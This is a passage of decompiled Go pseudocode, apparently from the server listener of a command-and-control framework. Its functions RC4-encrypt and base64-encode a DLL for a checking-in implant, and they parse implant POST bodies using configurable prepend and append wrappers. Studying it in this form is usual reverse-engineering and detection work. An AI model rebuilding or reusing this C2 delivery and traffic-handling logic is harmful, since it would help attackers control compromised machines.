      v70 = (void **)runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B590C0, *v193, v193[1]);
      v71 = *v193;
      v72 = v193[1];
      v158 = v70[2];
      v180 = *v70;
      v73 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, qword_B590C0, v71, v72);
      v73[1] = nullptr;
      v73[2] = v158;
      if ( dword_B89DB0 != 0 )
      {
        v75 = runtime.gcWriteBarrier2();
        v74 = v180;
        *v75 = v180;
        v75[1] = *v73;
      }
      else
      {
        v74 = v180;
      }
      *v73 = v74;
      v76 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v76 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v76);
      v77 = v138;
      if ( v138 != 0 )
      {
        v78 = runtime.memequal(v138 + v168 - 1, &unk_90EFE0, 1);
        v77 = v138;
      }
      else
      {
        v78 = 0;
      }
      if ( (_BYTE)v78 != 0 )
      {
        v79 = v77 - 1;
        if ( v77 == 0 )
          runtime.panicSliceAlen(v78, v79, -1);
      }
      else
      {
        v79 = v77;
      }
      v41 = v79;
      v42 = v168;
    }
  }
  else
  {
    v41 = 0;
    v42 = 0;
  }
  v144 = v41;
  v170 = v42;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v186 = 0;
  v187 = 0;
  v188 = 0;
  memset(v190, 0, 272);
  *(_QWORD *)&v187 = v190;
  HIDWORD(v186) = runtime.fastrand();
  memset(v189, 0, sizeof(v189));
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59018, v189);
  while ( v189[0] != 0 )
  {
    v140 = *(_QWORD *)v189[1];
    v43 = *(_QWORD *)v189[0];
    v44 = *(_QWORD *)(v189[0] + 8LL);
    v164 = *(void **)(v189[1] + 8LL);
    v45 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, &v186, v43, v44);
    *v45 = v140;
    if ( dword_B89DB0 != 0 )
    {
      v47 = runtime.gcWriteBarrier2();
      v46 = v164;
      *v47 = v164;
      v47[1] = (void *)v45[1];
    }
    else
    {
      v46 = v164;
    }
    v45[1] = v46;
    runtime.mapiternext(v189);
  }
  v48 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v48 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v48);
  v209 = main.process_badger_upload((__int64)&v186, *v193, v193[1], v170, v144);
  result._0 = v209._0;
  result._1 = v209._1;
  if ( v209._1 != 0 )
  {
    v223 = runtime.stringtoslicebyte(v160);
    v182 = (uint8 *)v223._0;
    v158 = (void *)v223._1;
    v157 = v223._2;
    v224 = runtime.stringtoslicebyte(v159);
    v225 = main.rc4EncryptDllToBytes(v182, (signed __int64)v158, v157, v224._0, v224._1, v224._2);
    v210 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v225._0, v225._1, v225._2);
    v170 = v210._0;
    v207 = strconv.FormatInt(v210._1, 10);
    LODWORD(v131) = v207._0;
    LODWORD(v132) = v207._1;
    v211 = runtime.concatstring3(0, "[sent ", 6, v131, v132, " bytes]", 7);
    v158 = (void *)v211._1;
    v184 = (uint8 *)v211._0;
    v183 = *v193;
    v157 = v193[1];
    v203 = ($32A4245DB8AED97C8C0E79D795C32F8B *)runtime.newobject(&RTYPE_$32A4245DB8AED97C8C0E79D795C32F8B);
    v203->.F = (uintptr)main.process_badger_checkin.func5;
    v203->.autotmp_117.len = (__int64)v158;
    if ( dword_B89DB0 != 0 )
    {
      v50 = runtime.gcWriteBarrier1();
      v49 = v184;
      *v50 = v184;
    }
    else
    {
      v49 = v184;
    }
    v203->.autotmp_117.str = v49;
    v203->.autotmp_118.len = v157;
    if ( dword_B89DB0 != 0 )
    {
      v52 = runtime.gcWriteBarrier1();
      v51 = (uint8 *)v183;
      *v52 = (void *)v183;
    }
    else
    {
      v51 = (uint8 *)v183;
    }
    v203->.autotmp_118.str = v51;
    runtime.newproc(v203);
    result._1 = v210._1;
    result._0 = v170;
  }
  return result;
}


/* ---- main.process_badger_checkin.func1  @ ./brute_listener_api.go:1546  ---- */


/* ---- main.process_badger_checkin.func2  @ ./brute_listener_api.go:1576  ---- */


/* ---- main.process_badger_checkin.func3  @ ./brute_listener_api.go:1585  ---- */


/* ---- main.process_badger_checkin.func4  @ ./brute_listener_api.go:1631  ---- */


/* ---- main.process_badger_checkin.func5  @ ./brute_listener_api.go:1655  ---- */


/* ---- main.(*c2_arghandler).http_request_handler  @ ./brute_listener_api.go:1661  ---- */
// main.(*c2_arghandler).http_request_handler
void __golang `main.(*c2_arghandler).http_request_handler`(
        `*main.c2_arghandler` a1,
        `net/http.ResponseWriter` a2,
        `*net/http.Request` a3)
{
  __int64 v3; // r14
  void *tab; // rbx
  __int64 v5; // rax
  __int64 *v6; // rdx
  unsigned __int64 v7; // rcx
  char v8; // dl
  char v9; // al
  __int64 *v10; // rdx
  unsigned __int64 v11; // rdx
  unsigned int v12; // eax
  unsigned __int64 v13; // rcx
  __int64 v14; // rbx
  __int64 *v15; // rdx
  __int64 v16; // rsi
  __int64 v17; // rdx
  __int64 *v18; // rdx
  __int64 v19; // rsi
  __int64 v20; // rdx
  __int64 *v21; // rdx
  __int64 v22; // rsi
  __int64 v23; // rdx
  RTYPE *v24; // rdx
  __int64 v25; // rsi
  __int64 *v26; // r8
  __int64 v27; // r9
  __int64 v28; // r8
  __int64 v29; // rax
  __int64 v30; // rcx
  __int64 v31; // rbx
  __int64 v32; // rdi
  __int64 v33; // r10
  __int64 v34; // r11
  __int64 v35; // r12
  RTYPE *v36; // r13
  __int64 v37; // r15
  __int64 v38; // rdx
  __int64 v39; // rsi
  unsigned __int32 v40; // r11d
  `map[string]interface {}` badger_post_data; // rax
  unsigned __int8 v42; // di
  char *v43; // rbx
  unsigned __int64 v44; // rcx
  char v45; // al
  __int64 len; // rcx
  __int64 v47; // rax
  char v48; // si
  __int64 v49; // rbx
  bool v50; // zf
  void **v51; // rax
  string *v52; // rdx
  void **v53; // r11
  __int64 v54; // rax
  RTYPE *v55; // rdx
  void *v56; // r8
  __int64 v57; // rbx
  bool v58; // zf
  __int64 v59; // rax
  RTYPE *v60; // rdx
  __int64 v61; // r8
  __int64 v62; // rbx
  bool v63; // zf
  _BYTE *v64; // rax
  __int64 v65; // rdx
  __int64 v66; // rax
  __int64 v67; // rdx
  void *v68; // r12
  _QWORD *v69; // rax
  __int64 v70; // rdx
  __int64 v71; // rbx
  _BOOL8 v72; // rcx
  _QWORD *v73; // rax
  _QWORD *v74; // rax
  __int64 v75; // rdx
  _QWORD *v76; // rax
  _QWORD *v77; // rax
  __int64 v78; // rdx
  unsigned __int64 v79; // rax
  __int64 v80; // rbx
  void **v81; // rax
  string *v82; // rdx
  void **v83; // r11
  _QWORD *v84; // rax
  void *v85; // rcx
  void **v86; // r11
  __int64 v87; // rbx
  __int64 v88; // rax
  uint8 *v89; // rcx
  void **v90; // r11
  __int64 v91; // rax
  __int64 *v92; // rdx
  unsigned __int32 v93; // edx
  __int64 v94; // rcx
  __int64 v95; // rax
  char v96; // r8
  __int64 v97; // rbx
  bool v98; // zf
  _QWORD *v99; // rax
  __int64 v100; // rax
  RTYPE *v101; // rdx
  __int64 v102; // rbx
  unsigned __int32 v103; // esi
  unsigned __int64 v104; // rsi
  __int64 *v105; // rax
  __int64 v106; // r9
  __int64 v107; // rax
  _QWORD *v108; // rax
  _QWORD *v109; // rax
  __int64 v110; // rcx
  void **v111; // r11
  _QWORD *v112; // rax
  _QWORD *v113; // rax
  __int64 v114; // rcx
  void **v115; // r11
  _QWORD *v116; // rax
  _QWORD *v117; // rax
  __int64 v118; // rsi
  void **v119; // r11
  _QWORD *v120; // rax
  _QWORD *v121; // rax
  void *v122; // rcx
  _QWORD *v123; // rax
  __int64 v124; // rdx
  void **v125; // r11
  _QWORD *v126; // rax
  _QWORD *v127; // rax
  __int64 v128; // rbx
  __int64 v129; // rax
  __int64 v130; // rax
  __int64 v131; // rcx
  __int64 v132; // rdi
  _QWORD *v133; // rax
  void *v134; // rcx
  void **v135; // r11
  _QWORD *v136; // rax
  void *v137; // rdx
  _QWORD *v138; // rax
  void *v139; // rdx
  _QWORD *v140; // rax
  void *v141; // rdx
  _QWORD *v142; // rax
  __int64 v143; // rsi
  void **v144; // r11
  _QWORD *v145; // rax
  _QWORD *v146; // rax
  __int64 *v147; // rcx
  unsigned __int32 v148; // esi
  void *v149; // rcx
  void **v150; // r11
  __int64 v151; // r11
  void **v152; // rax
  string *v153; // rdx
  void **v154; // r11
  _QWORD *v155; // rax
  void *v156; // rdx
  void **v157; // rax
  string *v158; // rdx
  void **v159; // r11
  int v160; // r11d
  __int64 v161; // rax
  uint8 *v162; // rcx
  void **v163; // r11
  __int64 (__golang *v164)(void *); // rdi
  __int64 v165; // rax
  uint8 *v166; // rdx
  void **v167; // r11
  void **v168; // rax
  string *v169; // rcx
  void **v170; // r11
  __int64 v171; // rax
  uint8 *v172; // rcx
  void **v173; // r11
  __int64 (__golang *v174)(void *); // rdi
  __int64 v175; // rax
  uint8 *v176; // rdx
  void **v177; // r11
  void **v178; // rax
  string *v179; // rcx
  void **v180; // r11
  __int64 v181; // rax
  uint8 *v182; // rcx
  void **v183; // r11
  _QWORD *v184; // rax
  _QWORD *v185; // rax
  _QWORD *v186; // rax
  __int64 v187; // rcx
  void **v188; // r11
  __int64 v189; // rbx
  __int64 v190; // rax
  __int64 v191; // rax
  uint8 *v192; // rcx
  void **v193; // r11
  __int64 (__golang *v194)(void *); // rdi
  __int64 v195; // rax
  uint8 *v196; // rdx
  void **v197; // r11
  void **v198; // rax
  string *v199; // rcx
  void **v200; // r11
  __int64 v201; // rax
  uint8 *v202; // rcx
  void **v203; // r11
  __int64 v204; // r12
  __int64 v205; // r13
  __int64 v206; // rbx
  __int64 v207; // rax
  __int64 (__golang *v208)(void *); // rdi
  __int64 v209; // rax
  uint8 *v210; // rdx
  void **v211; // r11
  void **v212; // rax
  string *v213; // rcx
  void **v214; // r11
  unsigned __int64 v215; // rbx
  __int64 v216; // rax
  __int64 v217; // rbx
  __int64 v218; // rcx
  __int64 v219; // rax
  __int64 v220; // rax
  __int64 v221; // rbx
  __int64 v222; // rcx
  unsigned __int64 v223; // rbx
  char v224; // bl
  __int64 v225; // rax
  __int64 v226; // rbx
  __int64 v227[32]; // [rsp+10h] [rbp-958h] BYREF
  char v228; // [rsp+11Ch] [rbp-84Ch]
  char v229; // [rsp+11Dh] [rbp-84Bh]
  unsigned __int8 v230; // [rsp+11Eh] [rbp-84Ah]
  char v231; // [rsp+11Fh] [rbp-849h]
  unsigned __int64 v232; // [rsp+120h] [rbp-848h]
  __int64 v233; // [rsp+128h] [rbp-840h]
  __int64 v234; // [rsp+130h] [rbp-838h]
  __int64 v235; // [rsp+138h] [rbp-830h]
  __int64 v236; // [rsp+140h] [rbp-828h]
  __int64 v237; // [rsp+148h] [rbp-820h]
  __int64 v238; // [rsp+150h] [rbp-818h]
  __int64 v239; // [rsp+158h] [rbp-810h]
  __int64 v240; // [rsp+160h] [rbp-808h]
  __int64 v241; // [rsp+168h] [rbp-800h]
  __int64 v242; // [rsp+170h] [rbp-7F8h]
  RTYPE *v243; // [rsp+178h] [rbp-7F0h]
  __int64 v244; // [rsp+180h] [rbp-7E8h]
  __int64 v245; // [rsp+188h] [rbp-7E0h]
  __int64 v246; // [rsp+190h] [rbp-7D8h]
  __int64 v247; // [rsp+198h] [rbp-7D0h]
  unsigned __int64 v248; // [rsp+1A0h] [rbp-7C8h]
  unsigned __int64 v249; // [rsp+1A8h] [rbp-7C0h]
  unsigned __int64 v250; // [rsp+1B0h] [rbp-7B8h]
  __int64 v251; // [rsp+1B8h] [rbp-7B0h]
  __int64 v252; // [rsp+1C0h] [rbp-7A8h]
  __int64 v253; // [rsp+1C8h] [rbp-7A0h]
  __int64 v254; // [rsp+1D0h] [rbp-798h]
  __int64 v255; // [rsp+1D8h] [rbp-790h]
  __int64 v256; // [rsp+1E0h] [rbp-788h]
  RTYPE *v257; // [rsp+1E8h] [rbp-780h]
  RTYPE *v258; // [rsp+1F0h] [rbp-778h]
  RTYPE *v259; // [rsp+1F8h] [rbp-770h]
  RTYPE *v260; // [rsp+200h] [rbp-768h]
  __int64 v261; // [rsp+208h] [rbp-760h]
  __int64 v262; // [rsp+210h] [rbp-758h]
  __int64 v263; // [rsp+218h] [rbp-750h]
  __int64 v264; // [rsp+220h] [rbp-748h]
  __int64 v265; // [rsp+228h] [rbp-740h]
  __int64 v266; // [rsp+230h] [rbp-738h]
  __int64 v267; // [rsp+238h] [rbp-730h]
  __int64 v268; // [rsp+240h] [rbp-728h]
  __int64 v269; // [rsp+248h] [rbp-720h]
  __int64 v270; // [rsp+250h] [rbp-718h]
  __int64 v271; // [rsp+258h] [rbp-710h]
  __int64 v272; // [rsp+260h] [rbp-708h]
  RTYPE *v273; // [rsp+268h] [rbp-700h]
  __int64 v274; // [rsp+270h] [rbp-6F8h]
  __int64 v275; // [rsp+278h] [rbp-6F0h]
  __int64 v276; // [rsp+280h] [rbp-6E8h]
  __int64 v277; // [rsp+288h] [rbp-6E0h]
  __int64 v278; // [rsp+290h] [rbp-6D8h]
  __int64 v279; // [rsp+298h] [rbp-6D0h]
  __int64 v280; // [rsp+2A0h] [rbp-6C8h]
  RTYPE *v281; // [rsp+2A8h] [rbp-6C0h]
  __int64 v282; // [rsp+2B0h] [rbp-6B8h]
  __int64 v283; // [rsp+2B8h] [rbp-6B0h]
  __int64 v284; // [rsp+2C0h] [rbp-6A8h]
  char v285[32]; // [rsp+2C8h] [rbp-6A0h] BYREF
  char v286[32]; // [rsp+2E8h] [rbp-680h] BYREF
  char v287[32]; // [rsp+308h] [rbp-660h] BYREF
  char v288[32]; // [rsp+328h] [rbp-640h] BYREF
  char v289[32]; // [rsp+348h] [rbp-620h] BYREF
  char v290[32]; // [rsp+368h] [rbp-600h] BYREF
  char v291[32]; // [rsp+388h] [rbp-5E0h] BYREF
  char v292[32]; // [rsp+3A8h] [rbp-5C0h] BYREF
  uint8 *v293; // [rsp+3C8h] [rbp-5A0h]
  uint8 *v294; // [rsp+3D0h] [rbp-598h]
  uint8 *v295; // [rsp+3D8h] [rbp-590h]
  uint8 *v296; // [rsp+3E0h] [rbp-588h]
  void *v297; // [rsp+3E8h] [rbp-580h]
  void *v298; // [rsp+3F0h] [rbp-578h]
  __int64 v299; // [rsp+3F8h] [rbp-570h]
  __int64 v300; // [rsp+400h] [rbp-568h]
  void *v301; // [rsp+408h] [rbp-560h]
  void *v302; // [rsp+410h] [rbp-558h]
  __int64 v303; // [rsp+418h] [rbp-550h]
  __int64 v304; // [rsp+420h] [rbp-548h]
  __int64 v305; // [rsp+428h] [rbp-540h]
  __int64 v306; // [rsp+430h] [rbp-538h]
  __int64 v307; // [rsp+438h] [rbp-530h]
  uint8 *v308; // [rsp+440h] [rbp-528h]
  __int64 v309; // [rsp+448h] [rbp-520h]
  __int64 v310; // [rsp+450h] [rbp-518h]
  __int64 v311; // [rsp+458h] [rbp-510h]
  char *v312; // [rsp+460h] [rbp-508h]
  __int64 v313; // [rsp+468h] [rbp-500h]
  __int64 v314; // [rsp+470h] [rbp-4F8h]
  __int64 v315; // [rsp+478h] [rbp-4F0h]
  __int64 v316; // [rsp+480h] [rbp-4E8h]
  uint8 **v317; // [rsp+488h] [rbp-4E0h]
  uint8 **v318; // [rsp+490h] [rbp-4D8h]
  uint8 **v319; // [rsp+498h] [rbp-4D0h]
  uint8 **v320; // [rsp+4A0h] [rbp-4C8h]
  __int64 v321; // [rsp+4A8h] [rbp-4C0h]
  __int64 v322; // [rsp+4B0h] [rbp-4B8h]
  __int64 v323; // [rsp+4B8h] [rbp-4B0h]
  __int64 v324; // [rsp+4C0h] [rbp-4A8h]
  __int64 v325; // [rsp+4C8h] [rbp-4A0h]
  __int64 v326; // [rsp+4D0h] [rbp-498h]
  __int64 v327; // [rsp+4D8h] [rbp-490h]
  __int64 v328; // [rsp+4E0h] [rbp-488h]
  __int64 v329; // [rsp+4E8h] [rbp-480h]
  __int64 v330; // [rsp+4F0h] [rbp-478h]
  __int64 v331; // [rsp+4F8h] [rbp-470h]
  __int64 v332; // [rsp+500h] [rbp-468h]
  __int64 v333; // [rsp+508h] [rbp-460h]
  __int64 v334; // [rsp+510h] [rbp-458h]
  __int64 v335; // [rsp+518h] [rbp-450h]
  __int64 v336; // [rsp+520h] [rbp-448h]
  __int64 v337; // [rsp+528h] [rbp-440h]
  __int64 v338; // [rsp+530h] [rbp-438h]
  __int64 v339; // [rsp+538h] [rbp-430h]
  __int64 v340; // [rsp+540h] [rbp-428h]
  __int64 v341; // [rsp+548h] [rbp-420h]
  __int64 v342; // [rsp+550h] [rbp-418h]
  __int64 v343; // [rsp+558h] [rbp-410h]
  __int64 v344; // [rsp+560h] [rbp-408h]
  __int64 v345; // [rsp+568h] [rbp-400h]
  __int64 v346; // [rsp+570h] [rbp-3F8h]
  __int64 v347; // [rsp+578h] [rbp-3F0h]
  __int64 v348; // [rsp+580h] [rbp-3E8h]
  _BYTE *v349; // [rsp+588h] [rbp-3E0h]
  string *v350; // [rsp+590h] [rbp-3D8h]
  string *v351; // [rsp+598h] [rbp-3D0h]
  string *v352; // [rsp+5A0h] [rbp-3C8h]
  string *v353; // [rsp+5A8h] [rbp-3C0h]
  __int64 v354; // [rsp+5B0h] [rbp-3B8h]
  string *v355; // [rsp+5B8h] [rbp-3B0h]
  string *v356; // [rsp+5C0h] [rbp-3A8h]
  __int64 v357; // [rsp+5C8h] [rbp-3A0h]
  __int64 v358; // [rsp+5D0h] [rbp-398h]
  __int64 v359; // [rsp+5D8h] [rbp-390h]
  __int64 *v360; // [rsp+5E0h] [rbp-388h]
  string *v361; // [rsp+5E8h] [rbp-380h]
  string *v362; // [rsp+5F0h] [rbp-378h]
  __int64 v363; // [rsp+5F8h] [rbp-370h]
  uint8 *data; // [rsp+600h] [rbp-368h]
  _QWORD v365[2]; // [rsp+608h] [rbp-360h] BYREF
  __int128 v366; // [rsp+618h] [rbp-350h] BYREF
  time.Time v367; // [rsp+628h] [rbp-340h]
  __int128 v368; // [rsp+640h] [rbp-328h] BYREF
  __int128 v369; // [rsp+650h] [rbp-318h]
  __int128 v370; // [rsp+660h] [rbp-308h]
  __int128 v371; // [rsp+670h] [rbp-2F8h]
  __int128 v372; // [rsp+680h] [rbp-2E8h]
  __int128 v373; // [rsp+690h] [rbp-2D8h]
  __int128 v374; // [rsp+6A0h] [rbp-2C8h]
  __int128 v375; // [rsp+6B0h] [rbp-2B8h]
  __int128 v376; // [rsp+6C0h] [rbp-2A8h]
  __int128 v377; // [rsp+6D0h] [rbp-298h]
  __int128 v378; // [rsp+6E0h] [rbp-288h]
  __int128 v379; // [rsp+6F0h] [rbp-278h]
  __int128 v380; // [rsp+700h] [rbp-268h]
  __int128 v381; // [rsp+710h] [rbp-258h]
  _QWORD v382[12]; // [rsp+720h] [rbp-248h] BYREF
  __int64 v383[20]; // [rsp+780h] [rbp-1E8h]
  _BYTE v384[328]; // [rsp+820h] [rbp-148h] BYREF
  `*main.c2_arghandler` v385; // [rsp+970h] [rbp+8h]
  main.c2_arghandler *v386; // [rsp+970h] [rbp+8h]
  `*net/http.Request` v387; // [rsp+988h] [rbp+20h]
  `net/http.Request` *v388; // [rsp+988h] [rbp+20h]
  `[1]string` *`p_[1]string`; // 0:rax.8
  `[1]string` *v390; // 0:rax.8
  `struct { F uintptr; .autotmp_283 string }` *v391; // 0:rax.8
  $EC4A0B44E2F7C01C4D169825565CBC7B *v392; // 0:rax.8
  `[1]string` *v393; // 0:rax.8
  `[1]string` *v394; // 0:rax.8
  `struct { F uintptr; .autotmp_286 string }` *v395; // 0:rax.8
  `[1]string` *v396; // 0:rax.8
  `struct { F uintptr; .autotmp_285 string }` *v397; // 0:rax.8
  `[1]string` *v398; // 0:rax.8
  `struct { F uintptr; .autotmp_281 string }` *v399; // 0:rax.8
  `struct { F uintptr; .autotmp_282 string }` *v400; // 0:rax.8
  `[1]string` *v401; // 0:rax.8
  `struct { F uintptr; .autotmp_279 string }` *v402; // 0:rax.8
  `[1]string` *v403; // 0:rax.8
  `net/http.ResponseWriter` v404; // 0:^978.16
  `net/http.ResponseWriter` v405; // 0:^978.16
  string v406; // 0:rdi.16
  __QWORD__BYTE v407; // 0:kr20_16.16
  __QWORD__BYTE v408; // 0:kr30_16.16
  _2__QWORDs v409; // 0:kr40_16.16
  __QWORD__BYTE v410; // 0:kr50_16.16
  _2__QWORDs v411; // 0:kr80_16.16
  __QWORD__BYTE v412; // 0:kr90_16.16
  __QWORD__BYTE v413; // 0:krC0_16.16
  __QWORD__BYTE v414; // 0:krD0_16.16
  __QWORD__BYTE v415; // 0:krE0_16.16
  __QWORD__BYTE v416; // 0:krF0_16.16
  string v417; // 0:kr100_16.16
  _2__QWORDs v418; // 0:kr110_16.16
  _2__QWORDs v419; // 0:kr2A0_16.16
  _2__QWORDs v420; // 0:kr2B0_16.16
  _2__QWORDs v421; // 0:kr320_16.16
  _2__QWORDs v422; // 0:kr340_16.16
  _2__QWORDs v423; // 0:kr3A0_16.16
  _2__QWORDs v424; // 0:kr3B0_16.16
  _2__QWORDs v425; // 0:kr3C0_16.16
  _2__QWORDs v426; // 0:kr3D0_16.16
  _2__QWORDs v427; // 0:kr3E0_16.16
  string v428; // 0:kr420_16.16
  _2__QWORDs v429; // 0:kr430_16.16
  string v430; // 0:kr460_16.16
  _2__QWORDs v431; // 0:kr470_16.16
  _2__QWORDs v432; // 0:kr480_16.16
  _2__QWORDs v433; // 0:kr490_16.16
  _2__QWORDs v434; // 0:kr4C0_16.16
  _2__QWORDs v435; // 0:kr4D0_16.16
  _2__QWORDs v436; // 0:kr4E0_16.16
  _2__QWORDs v437; // 0:kr520_16.16
  _2__QWORDs v438; // 0:kr530_16.16
  _2__QWORDs v439; // 0:kr560_16.16
  _2__QWORDs v440; // 0:kr570_16.16
  _2__QWORDs v441; // 0:kr580_16.16
  _2__QWORDs v442; // 0:kr590_16.16
  _2__QWORDs v443; // 0:kr5E0_16.16
  _2__QWORDs v444; // 0:kr5F0_16.16
  _2__QWORDs v445; // 0:kr640_16.16
  _2__QWORDs v446; // 0:kr650_16.16
  _2__QWORDs v447; // 0:kr680_16.16
  _2__QWORDs v448; // 0:kr690_16.16
  _3__QWORDs v449; // 0:kr60_24.24
  _3__QWORDs v450; // 0:krA0_24.24
  _3__QWORDs v451; // 0:kr360_24.24
  _3__QWORDs v452; // 0:kr388_24.24
  _3__QWORDs v453; // 0:kr400_24.24
  time.Time v454; // 0:kr440_24.24
  _3__QWORDs v455; // 0:kr4A0_24.24
  _3__QWORDs v456; // 0:kr500_24.24
  _3__QWORDs v457; // 0:kr540_24.24
  _3__QWORDs v458; // 0:kr5A0_24.24
  _3__QWORDs v459; // 0:kr600_24.24
  _3__QWORDs v460; // 0:kr628_24.24
  _3__QWORDs v461; // 0:kr660_24.24
  _3__QWORDs v462; // 0:kr6E8_24.24
  _4__QWORDs All; // 0:kr00_32.32
  _5__QWORDs v464; // 0:kr6B0_40.40
  _7__QWORDs v465; // 0:kr260_56.56
  _8__QWORDs v466; // 0:kr2E0_64.64
  _8__QWORDs__QWORD_x32 v467; // 0:kr120_320.320
  string v468; // 0:rbx.8,8:rcx.8
  string v469; // 0:rbx.8,8:rcx.8
  time.Time v470; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v227[16] <= *(_QWORD *)(v3 + 16) )
  {
    v386 = a1;
    v405 = a2;
    v388 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v386;
    a2 = v405;
    a3 = v388;
  }
  if ( a3->Method.len != 4 || *(_DWORD *)a3->Method.str != 1414745936 )
  {
    main.root_uri_handler(a2.tab, a2.data);
    return;
  }
  v385 = a1;
  v387 = a3;
  v404 = a2;
  tab = a3->Body.tab;
  data = (uint8 *)a3->Body.data;
  v5 = runtime.convI2I(&RTYPE_io.Reader, tab);
  All = io.ReadAll(v5, data);
  if ( All._3 != 0 )
    goto LABEL_200;
  v253 = All._2;
  v252 = All._1;
  v314 = All._0;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v407 = runtime.mapaccess2_faststr(
           &`RTYPE_map[string]interface {}`,
           qword_B59100,
           v385->this_c2_id.str,
           v385->this_c2_id.len);
  if ( v407._1 != 0 )
  {
    if ( *(RTYPE **)v407._0 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v407._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v303 = *(_QWORD *)(v407._0 + 8LL);
    v408 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "prepend", 7);
    if ( v408._1 != 0 )
    {
      if ( *(RTYPE **)v408._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v408._0, &RTYPE_string, &`RTYPE_interface {}`);
      v6 = *(__int64 **)(v408._0 + 8LL);
      v251 = v6[1];
      v313 = *v6;
      v409 = runtime.slicebytetostring(v292, v314, v252);
      v215 = v409._1;
      v7 = v251;
      if ( v409._1 >= v251 )
      {
        v249 = v409._1;
        v310 = v409._0;
        v9 = runtime.memequal(v409._0, v313, v251);
        v7 = v251;
        v215 = v249;
        v8 = v9;
      }
      else
      {
        v8 = 0;
      }
      if ( v8 != 0 && v215 < v7 )
        runtime.panicSliceB(v7, v215);
      v449 = runtime.stringtoslicebyte(0);
      v216 = v449._0;
      v217 = v449._1;
      v218 = v449._2;
    }
    else
    {
      v217 = v252;
      v216 = v314;
      v218 = v253;
    }
    v253 = v218;
    v252 = v217;
    v314 = v216;
    v410 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "append", 6);
    if ( v410._1 != 0 )
    {
      if ( *(RTYPE **)v410._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v410._0, &RTYPE_string, &`RTYPE_interface {}`);
      v10 = *(__int64 **)(v410._0 + 8LL);
      v245 = v10[1];
      v306 = *v10;
      v411 = runtime.slicebytetostring(v291, v314, v252);
      v219 = v411._0;
      v11 = v245;
      if ( v411._1 < v245 )
      {
        v13 = v411._1;
        v14 = 0;
      }
      else
      {
        if ( v411._1 < (unsigned __int64)(v411._1 - v245) )
          runtime.panicSliceB(v411._1 - v245, v411._1 - v245);
        v284 = v411._1;
        v309 = v411._0;
        v12 = runtime.memequal(v411._0 + ((v411._1 - v245) & (-v245 >> 63)), v306, v245);
        v13 = v284;
        v11 = v245;
        v14 = v12;
        v219 = v309;
      }
      if ( (_BYTE)v14 != 0 && v13 < v11 )
        runtime.panicSliceAlen(v219, v14, v13 - v11);
      v450 = runtime.stringtoslicebyte(0);
      v220 = v450._0;
      v221 = v450._1;
      v222 = v450._2;
    }
    else
    {
      v221 = v252;
      v222 = v253;
      v220 = v314;
    }
    v252 = v221;
    v253 = v222;
    v314 = v220;
    v412 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "prepend_response", 16);
    if ( v412._1 != 0 )
    {
      if ( *(RTYPE **)v412._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v412._0, &RTYPE_string, &`RTYPE_interface {}`);
      v15 = *(__int64 **)(v412._0 + 8LL);
      v16 = *v15;
      v17 = v15[1];
    }
    else
    {
      v17 = 0;
      v16 = 0;
    }
    v274 = v17;
    v340 = v16;
    v413 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "append_response", 15);
    if ( v413._1 != 0 )
    {
      if ( *(RTYPE **)v413._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v413._0, &RTYPE_string, &`RTYPE_interface {}`);
      v18 = *(__int64 **)(v413._0 + 8LL);
      v19 = *v18;
      v20 = v18[1];
    }
    else
    {
      v20 = 0;
      v19 = 0;
    }
    v276 = v20;
    v342 = v19;
    v414 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "empty_response", 14);
    if ( v414._1 != 0 )
    {
      if ( *(RTYPE **)v414._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v414._0, &RTYPE_string, &`RTYPE_interface {}`);
      v21 = *(__int64 **)(v414._0 + 8LL);
      v22 = *v21;
      v23 = v21[1];
    }
    else
    {
      v23 = 0;
      v22 = 0;
    }
    v275 = v23;
    v341 = v22;
    v415 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "response_headers", 16);
    v229 = v415._1;
    v273 = *(RTYPE **)v415._0;
    v339 = *(_QWORD *)(v415._0 + 8LL);
    v416 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v303, "data_encoding", 13);
    v24 = nullptr;
    if ( v229 != 0 )
      v24 = v273;
    v25 = 0;
    if ( v229 != 0 )
      v25 = v339;
    if ( v416._1 != 0 )
    {
      if ( *(RTYPE **)v416._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v416._0, &RTYPE_string, &`RTYPE_interface {}`);
      v26 = *(__int64 **)(v416._0 + 8LL);
      v27 = *v26;
      v28 = v26[1];
    }
    else
    {
      v28 = 0;
      v27 = 0;
    }
    v29 = v253;
    v30 = v252;
    v31 = v274;
    v32 = v340;
    v33 = v342;
    v34 = v275;
    v35 = v341;
    v36 = v24;
    v37 = v25;
    v38 = v314;
    v39 = v276;
  }
  else
  {
    v28 = 0;
    v27 = 0;
    v29 = v253;
    v30 = v252;
